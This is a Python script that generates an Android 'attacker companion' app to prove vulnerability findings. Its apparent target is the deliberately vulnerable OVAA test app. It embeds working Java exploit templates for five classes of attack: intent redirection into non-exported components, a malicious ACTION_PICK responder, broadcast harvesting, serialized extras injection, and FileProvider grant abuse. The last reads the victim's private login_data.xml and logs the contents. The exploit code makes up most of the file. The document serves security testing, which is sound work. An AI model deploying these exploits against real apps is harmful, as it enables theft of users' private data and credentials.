#!/usr/bin/env python3
"""gen-companion.py — stamp a focused attacker companion app for ONE companion-class candidate.

Companion-only Oversecured classes (C5 intent-redirect, C6 implicit-pick, C7 broadcast harvest,
C8 deser-extras, C10 grant-chain) cannot be fired with adb am/content — they need a second app.
This generator copies the gradle template and writes a per-candidate AndroidManifest + Evil.java
wired to the victim's component/action/authority, then `gradle assembleDebug` (SDK required)
produces app/build/outputs/apk/debug/app-debug.apk for prove-android.py --companion-apk.

Usage:
  gen-companion.py --class C5_intent_redirect --victim-pkg oversecured.ovaa \
    --component oversecured.ovaa.activities.LoginActivity \
    [--action ...] [--authority ...] [--target-file /data/.../login_data.xml] --out /tmp/evil
"""
import argparse, os, shutil, pathlib

TPL = pathlib.Path(__file__).resolve().parent / 'template'

JAVA = {
'C5_intent_redirect': '''package rig.companion;
import android.app.Activity; import android.content.*; import android.os.Bundle;
public class Evil extends Activity {
  protected void onCreate(Bundle b){ super.onCreate(b);
    // nest an Intent at a NON-exported victim component; the exported deputy re-fires it with victim identity
    Intent inner = new Intent();
    inner.setClassName("%VICTIM%", "%VICTIM%.activities.WebViewActivity");
    inner.putExtra("url", "file:///data/data/%VICTIM%/shared_prefs/login_data.xml");
    Intent outer = new Intent();
    outer.setClassName("%VICTIM%", "%COMPONENT%");
    outer.putExtra("redirect_intent", inner);
    startActivity(outer);
    finish();
  }
}''',
'C6_implicit_pick': '''package rig.companion;
import android.app.Activity; import android.content.*; import android.net.Uri; import android.os.Bundle;
// Registered for ACTION_PICK/GET_CONTENT; returns a file:// at the victim's OWN private file.
public class Evil extends Activity {
  protected void onCreate(Bundle b){ super.onCreate(b);
    Intent r = new Intent();
    r.setData(Uri.parse("file://%TARGET_FILE%"));
    setResult(Activity.RESULT_OK, r);
    finish();
  }
}''',
'C7_insecure_bcast': '''package rig.companion;
import android.content.*; import android.util.Log;
public class Evil extends BroadcastReceiver {
  public void onReceive(Context c, Intent i){
    Log.i("RIG_COMPANION", "harvested broadcast extras: " + i.getExtras());
  }
}''',
'C8_deser_extras': '''package rig.companion;
import android.app.Activity; import android.content.*; import android.os.Bundle; import java.io.*;
public class Evil extends Activity {
  // minimal Serializable gadget stand-in; swap serialVersionUID/class to match the victim gadget
  static class Payload implements Serializable { String path = "%TARGET_FILE%"; }
  protected void onCreate(Bundle b){ super.onCreate(b);
    Intent i = new Intent(); i.setClassName("%VICTIM%", "%COMPONENT%");
    i.putExtra("x", new Payload());
    startActivity(i); finish();
  }
}''',
'C10_wide_fileprovider': '''package rig.companion;
import android.app.Activity; import android.content.*; import android.net.Uri; import android.os.Bundle;
public class Evil extends Activity {
  protected void onCreate(Bundle b){ super.onCreate(b);
    // ride a grant from the victim's exported deputy to its private/grantable provider
    Intent i = new Intent(); i.setClassName("%VICTIM%", "%COMPONENT%");
    i.setData(Uri.parse("content://%AUTHORITY%/root/data/data/%VICTIM%/shared_prefs/login_data.xml"));
    i.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
    startActivityForResult(i, 1); 
  }
  protected void onActivityResult(int rq,int rc,Intent d){
    try{ java.io.InputStream in=getContentResolver().openInputStream(d.getData());
      byte[] buf=new byte[4096]; int n=in.read(buf);
      android.util.Log.i("RIG_COMPANION","leaked:"+new String(buf,0,Math.max(n,0))); }catch(Exception e){}
    finish();
  }
}''',
}

MANIFEST = {
'C5_intent_redirect': '<activity android:name=".Evil" android:exported="true"/>',
'C8_deser_extras':    '<activity android:name=".Evil" android:exported="true"/>',
'C10_wide_fileprovider':'<activity android:name=".Evil" android:exported="true"/>',
'C6_implicit_pick':   '''<activity android:name=".Evil" android:exported="true">
      <intent-filter><action android:name="android.intent.action.PICK"/>
        <action android:name="android.intent.action.GET_CONTENT"/>
        <category android:name="android.intent.category.DEFAULT"/>
        <data android:mimeType="*/*"/></intent-filter></activity>''',
'C7_insecure_bcast':  '<receiver android:name=".Evil" android:exported="true"><intent-filter><action android:name="%ACTION%"/></intent-filter></receiver>',
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--class', dest='klass', required=True)
    ap.add_argument('--victim-pkg', required=True)
    ap.add_argument('--component', default='')
    ap.add_argument('--action', default='')
    ap.add_argument('--authority', default='')
    ap.add_argument('--target-file', default='/data/data/%s/shared_prefs/login_data.xml')
    ap.add_argument('--out', required=True)
    a = ap.parse_args()
    if a.klass not in JAVA:
        raise SystemExit(f"{a.klass} is not a companion class {list(JAVA)}")

    tgt = a.target_file if '%' not in a.target_file else a.target_file % a.victim_pkg
    subst = {'%VICTIM%': a.victim_pkg, '%COMPONENT%': a.component or (a.victim_pkg + '.MainActivity'),
             '%ACTION%': a.action, '%AUTHORITY%': a.authority, '%TARGET_FILE%': tgt}

    out = pathlib.Path(a.out)
    if out.exists():
        shutil.rmtree(out)
    shutil.copytree(TPL, out)
    jdir = out / 'app/src/main/java/rig/companion'
    jdir.mkdir(parents=True, exist_ok=True)
    java = JAVA[a.klass]
    for k, v in subst.items():
        java = java.replace(k, v)
    (jdir / 'Evil.java').write_text(java)

    comp_xml = MANIFEST[a.klass]
    for k, v in subst.items():
        comp_xml = comp_xml.replace(k, v)
    (out / 'app/src/main/AndroidManifest.xml').write_text(
        '<?xml version="1.0" encoding="utf-8"?>\n'
        '<manifest xmlns:android="http://schemas.android.com/apk/res/android">\n'
        '  <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>\n'
        '  <application android:label="rig-companion">\n'
        f'    {comp_xml}\n'
        '  </application>\n</manifest>\n')
    print(f"companion generated: {out}")
    print(f"build: (cd {out} && JAVA_HOME=/opt/homebrew/opt/openjdk@21/libexec/openjdk.jdk/Contents/Home ./gradlew assembleDebug)  ->  app/build/outputs/apk/debug/app-debug.apk")
    print(f"then:  prove-android.py --class {a.klass} --companion-apk {out}/app/build/outputs/apk/debug/app-debug.apk "
          f"--launch 'am start -n rig.companion/.Evil' --target <t> --name {a.klass}")


if __name__ == '__main__':
    main()
